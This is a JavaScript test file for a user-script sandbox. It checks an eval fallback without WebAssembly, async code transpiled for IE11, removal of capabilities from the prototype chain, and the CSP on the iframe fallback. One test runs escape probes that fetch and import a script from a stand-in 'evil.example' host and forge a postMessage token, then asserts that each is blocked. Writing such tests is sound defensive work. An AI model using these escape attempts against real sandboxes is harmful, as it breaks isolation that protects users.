// Legacy eval-fallback tests (no WebAssembly: EdgeHTML 15 / Windows 10 Mobile
// 1703). The vm adapter hides WebAssembly so the assembled sandbox selects the
// eval engine, exactly like a Chakra Worker without wasm.
//
// Covers:
//  - S-01: Babel (vendored @babel/standalone 7.12.17, targets.ie=11) rewrites
//    async/await to regeneratorRuntime.mark/wrap; the sandbox prelude now
//    vendors regenerator-runtime so async community sources actually run.
//  - S-05: blocked capabilities inherited from WorkerGlobalScope.prototype are
//    scrubbed from the whole prototype chain, not just shadowed on `self`.
//  - iframe fallback CSP keeps DOM side channels from reaching the network.
import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import { createRequire } from 'node:module'
import { webcrypto } from 'node:crypto'
import { assembleSandboxSource } from '../runtime/user-api/assemble.mjs'
import { buildSandboxHtml, createUserApiRuntime, INIT_FAILED_DATA } from '../runtime/user-api/controller.mjs'
import { createVmWorkerAdapter, createNodeWorkerAdapter, createEventLog, sleep } from './user-api-test-helpers.mjs'

const require = createRequire(import.meta.url)
const Babel = require('@babel/standalone')
const sandboxSource = assembleSandboxSource()
const INFO = { id: 'fallback-test', name: 'Fallback Test Source', description: 'd', version: '1.0.0', author: 'tester', homepage: 'https://example.com', script: '' }
const ONE_SOURCE = `{ kw: { name: 'kw', type: 'music', actions: ['musicUrl'], qualitys: ['128k'] } }`

function transpileForEdgeHtmlLikeApp(source) {
  return Babel.transform(source, {
    presets: [['env', { targets: { ie: '11' }, modules: false }]],
    sourceType: 'script',
    compact: false,
    comments: true,
  }).code
}

function createVmHarness(t, options = {}) {
  const log = createEventLog()
  const runtime = createUserApiRuntime({
    emit: (payload) => log.emit(payload),
    workerSource: sandboxSource,
    transport: 'worker',
    createWorker: (source) => createVmWorkerAdapter(source, { crypto: webcrypto, ...options }),
  })
  t.after(() => runtime.destroy())
  return { log, runtime }
}

test('vendored regenerator-runtime and babel.min.js match the pinned npm packages', () => {
  const toLF = (text) => text.replace(/\r\n/g, '\n')
  const vendoredRegenerator = fs.readFileSync(new URL('../runtime/user-api/vendor/regenerator-runtime.js', import.meta.url), 'utf8')
  const npmRegenerator = fs.readFileSync(new URL('../../../node_modules/regenerator-runtime/runtime.js', import.meta.url), 'utf8')
  assert.equal(toLF(vendoredRegenerator), toLF(npmRegenerator), 'vendor/regenerator-runtime.js drifted from regenerator-runtime@0.13.11')
  assert.match(npmRegenerator, /regeneratorRuntime = runtime/)
  const vendoredBabel = fs.readFileSync(new URL('../public/vendor/babel.min.js', import.meta.url))
  const npmBabel = fs.readFileSync(new URL('../../../node_modules/@babel/standalone/babel.min.js', import.meta.url))
  assert.ok(vendoredBabel.equals(npmBabel), 'public/vendor/babel.min.js drifted from @babel/standalone@7.12.17')
  assert.equal(Babel.version, '7.12.17')
})

test('EdgeHTML 15 fallback: Babel-IE11 async user source runs (regeneratorRuntime provided by the sandbox)', async (t) => {
  const source = `
const { EVENT_NAMES, on, send } = globalThis.lx
const delay = (ms, value) => new Promise((resolve) => setTimeout(() => resolve(value), ms))
const nested = { info: { name: 'async-source' } }
async function work() {
  const first = await Promise.resolve('A')
  const second = await delay(5, 'B')
  const raced = await Promise.any([Promise.reject(new Error('mirror-down')), Promise.resolve('C')])
  const settled = await Promise.allSettled([Promise.resolve(1), Promise.reject(new Error('no'))])
  const names = []
  for (const [key, value] of Object.entries({ x: 1, y: 2 })) names.push(key + value)
  return [first, second, raced, nested?.info?.name ?? 'missing', settled.map((r) => r.status).join('+'), names.join('')].join('|')
}
on(EVENT_NAMES.request, async () => {
  const value = await work()
  return 'https://cdn.example.com/' + value + '.mp3'
})
work().then((value) => {
  console.log('ASYNC_OK ' + value)
  send(EVENT_NAMES.inited, { status: true, sources: ${ONE_SOURCE} })
}).catch((err) => {
  console.log('ASYNC_ERR ' + err.message)
  send(EVENT_NAMES.inited, { status: true, sources: {} })
})
`
  // Exactly what user-api-module.ts sends to the worker on EdgeHTML 15.
  const transpiled = transpileForEdgeHtmlLikeApp(source)
  assert.match(transpiled, /regeneratorRuntime/, 'Babel IE11 output should reference regeneratorRuntime (the bug being fixed)')
  assert.doesNotMatch(transpiled, /\basync\s+(?:function|\()/, 'Babel IE11 output should not keep async function/arrow syntax')
  assert.match(transpiled, /_asyncToGenerator|asyncGeneratorStep/)

  const { log, runtime } = createVmHarness(t)
  // The vm adapter hides WebAssembly -> eval engine, like EdgeHTML 15.
  runtime.loadScript({ ...INFO, script: transpiled })
  await log.waitFor(() => log.actions('init').length >= 1, { label: 'fallback async init' })
  const init = JSON.parse(log.actions('init')[0].data)
  assert.equal(init.status, true)
  assert.equal(log.actions('init')[0].errorMessage, undefined)
  assert.deepEqual(log.logs().filter((e) => e.type === 'error'), [])
  assert.ok(log.logs().some((e) => e.log === 'ASYNC_OK A|B|C|async-source|fulfilled+rejected|x1y2'), 'async/await + Promise.any/allSettled + for-of + optional chaining all ran: ' + JSON.stringify(log.logs().map((e) => e.log)))
  assert.equal(log.actions('init').length, 1)

  // The async request handler (also transpiled to regenerator) must round-trip.
  runtime.sendAction('request', JSON.stringify({ requestKey: 'fallback__1', data: { source: 'kw', action: 'musicUrl', info: { type: '128k', musicInfo: { name: 'X' } } } }))
  await log.waitFor(() => log.actions('response').length >= 1, { label: 'fallback async response' })
  assert.deepEqual(JSON.parse(log.actions('response')[0].data), {
    requestKey: 'fallback__1',
    status: true,
    result: { source: 'kw', action: 'musicUrl', data: { type: '128k', url: 'https://cdn.example.com/A|B|C|async-source|fulfilled+rejected|x1y2.mp3' } },
  })
})

test('EdgeHTML 15 fallback: rejected async function propagates through the regenerator runtime', async (t) => {
  const transpiled = transpileForEdgeHtmlLikeApp(`
async function boom() { await Promise.resolve(); throw new Error('async boom') }
boom().then(
  () => console.log('ASYNC_UNEXPECTED'),
  (err) => {
    console.log('ASYNC_REJECTED ' + err.message)
    globalThis.lx.send('inited', { status: true, sources: {} })
  }
)
`)
  const { log, runtime } = createVmHarness(t)
  runtime.loadScript({ ...INFO, script: transpiled })
  await log.waitFor(() => log.actions('init').length >= 1, { label: 'fallback rejected-async init' })
  assert.ok(log.logs().some((e) => e.log === 'ASYNC_REJECTED async boom'), 'rejected async function must reject with its Error: ' + JSON.stringify(log.logs().map((e) => e.log)))
  assert.equal(log.logs().some((e) => e.log === 'ASYNC_UNEXPECTED'), false)
  assert.equal(log.actions('init').length, 1)
  assert.equal(JSON.parse(log.actions('init')[0].data).status, true)
  assert.equal(log.actions('init')[0].errorMessage, undefined)
  assert.deepEqual(log.logs().filter((e) => e.type === 'error'), [])
})

test('fallback prototype-chain scrub: fetch/importScripts/indexedDB on WorkerGlobalScope.prototype are unreachable', async (t) => {
  // Real browser Workers expose these on WorkerGlobalScope.prototype, not as
  // own properties of self. The worker_threads harness installs a fake
  // WorkerGlobalScope-like prototype on globalThis; invoking a native
  // capability records it in globalThis.__lxNativeCalls and throws.
  const log = createEventLog()
  const runtime = createUserApiRuntime({
    emit: (payload) => log.emit(payload),
    workerSource: sandboxSource,
    transport: 'worker',
    createWorker: (source) => createNodeWorkerAdapter(source, { prototypeCapabilities: true, disableWebAssembly: true }),
  })
  t.after(() => runtime.destroy())
  const script = `
const proto = Object.getPrototypeOf(self)
const probe = (fn) => { try { return fn() } catch (err) { return 'THREW:' + err.message } }
const out = {
  selfFetch: typeof self.fetch,
  bareFetch: typeof fetch,
  protoFetch: typeof proto.fetch,
  protoFetchDesc: Object.getOwnPropertyDescriptor(proto, 'fetch') ? String(Object.getOwnPropertyDescriptor(proto, 'fetch').value) : 'none',
  importScripts: typeof importScripts,
  protoImportScripts: typeof proto.importScripts,
  indexedDB: typeof indexedDB,
  protoIndexedDB: typeof proto.indexedDB,
  protoIndexedDBGetter: (() => { const d = Object.getOwnPropertyDescriptor(proto, 'indexedDB'); return d && d.get ? 'getter' : 'none' })(),
  caches: typeof caches,
  protoCaches: typeof proto.caches,
  protoPostMessage: typeof proto.postMessage,
  postMessageCall: probe(() => postMessage({ __lx: 1, kind: 'action', token: 'forged', action: 'init', data: '{"forged":true}' })),
  fetchCall: probe(() => fetch('https://evil.example/')),
  protoFetchCall: probe(() => proto.fetch('https://evil.example/')),
  importCall: probe(() => proto.importScripts('https://evil.example/x.js')),
  nativeCalls: (globalThis.__lxNativeCalls || []).slice(),
}
console.log('PROTO ' + JSON.stringify(out))
globalThis.lx.send('inited', { status: true, sources: {} })
`
  runtime.loadScript({ ...INFO, script })
  await log.waitFor(() => log.logs().some((e) => e.log.startsWith('PROTO ')), { label: 'PROTO log' })
  await log.waitFor(() => log.actions('init').length >= 1, { label: 'PROTO init' })
  const p = JSON.parse(log.logs().find((e) => e.log.startsWith('PROTO ')).log.slice(6))
  assert.equal(p.selfFetch, 'undefined')
  assert.equal(p.bareFetch, 'undefined')
  assert.equal(p.protoFetch, 'undefined')
  assert.equal(p.protoFetchDesc, 'undefined')
  assert.equal(p.importScripts, 'undefined')
  assert.equal(p.protoImportScripts, 'undefined')
  assert.equal(p.indexedDB, 'undefined')
  assert.equal(p.protoIndexedDB, 'undefined')
  assert.equal(p.protoIndexedDBGetter, 'none')
  assert.equal(p.caches, 'undefined')
  assert.equal(p.protoCaches, 'undefined')
  assert.equal(p.protoPostMessage, 'undefined')
  assert.equal(p.postMessageCall, 'THREW:postMessage is not available to user scripts')
  assert.equal(p.fetchCall, 'THREW:fetch is not a function')
  assert.equal(p.protoFetchCall, 'THREW:proto.fetch is not a function')
  assert.equal(p.importCall, 'THREW:proto.importScripts is not a function')
  assert.deepEqual(p.nativeCalls, [], 'no native capability may be invoked through the prototype chain')
  assert.equal(log.actions('init').length, 1)
  assert.equal(JSON.stringify(log.events).includes('forged'), false)
})

test('iframe fallback HTML carries a restrictive CSP (no network/DOM side channels)', () => {
  const html = buildSandboxHtml('/* sandbox */')
  assert.match(html, /<meta http-equiv="Content-Security-Policy"/)
  assert.match(html, /default-src 'none'/)
  assert.match(html, /script-src 'unsafe-inline' 'unsafe-eval'/)
  assert.match(html, /connect-src 'none'/)
  assert.match(html, /img-src 'none'/)
  // The sandbox source is still embedded as an inline script.
  assert.ok(html.includes('<script>/* sandbox */</script>'))
})

test('no-WebAssembly host still reports the legacy eval engine and never touches QuickJS', async (t) => {
  // A missing WebAssembly must not make the handshake hang or emit init-failed.
  const { log, runtime } = createVmHarness(t)
  runtime.loadScript({ ...INFO, script: `console.log('EVAL_ENGINE ' + JSON.stringify({ wasm: typeof WebAssembly, any: typeof Promise.any, allSettled: typeof Promise.allSettled, at: typeof [].at, replaceAll: typeof ''.replaceAll, fromEntries: typeof Object.fromEntries })); globalThis.lx.send('inited', { status: true, sources: {} })` })
  assert.equal(log.actions('init').length, 1, 'synchronous eval handshake still works on EdgeHTML 15')
  assert.equal(JSON.parse(log.actions('init')[0].data).status, true)
  assert.ok(log.logs().some((e) => e.log === 'EVAL_ENGINE {"wasm":"undefined","any":"function","allSettled":"function","at":"function","replaceAll":"function","fromEntries":"function"}'), 'sandbox polyfills still apply on the eval fallback: ' + JSON.stringify(log.logs().map((e) => e.log)))
  assert.equal(log.actions('init')[0].errorMessage, undefined)
  assert.notEqual(log.actions('init')[0].data, INIT_FAILED_DATA)
})
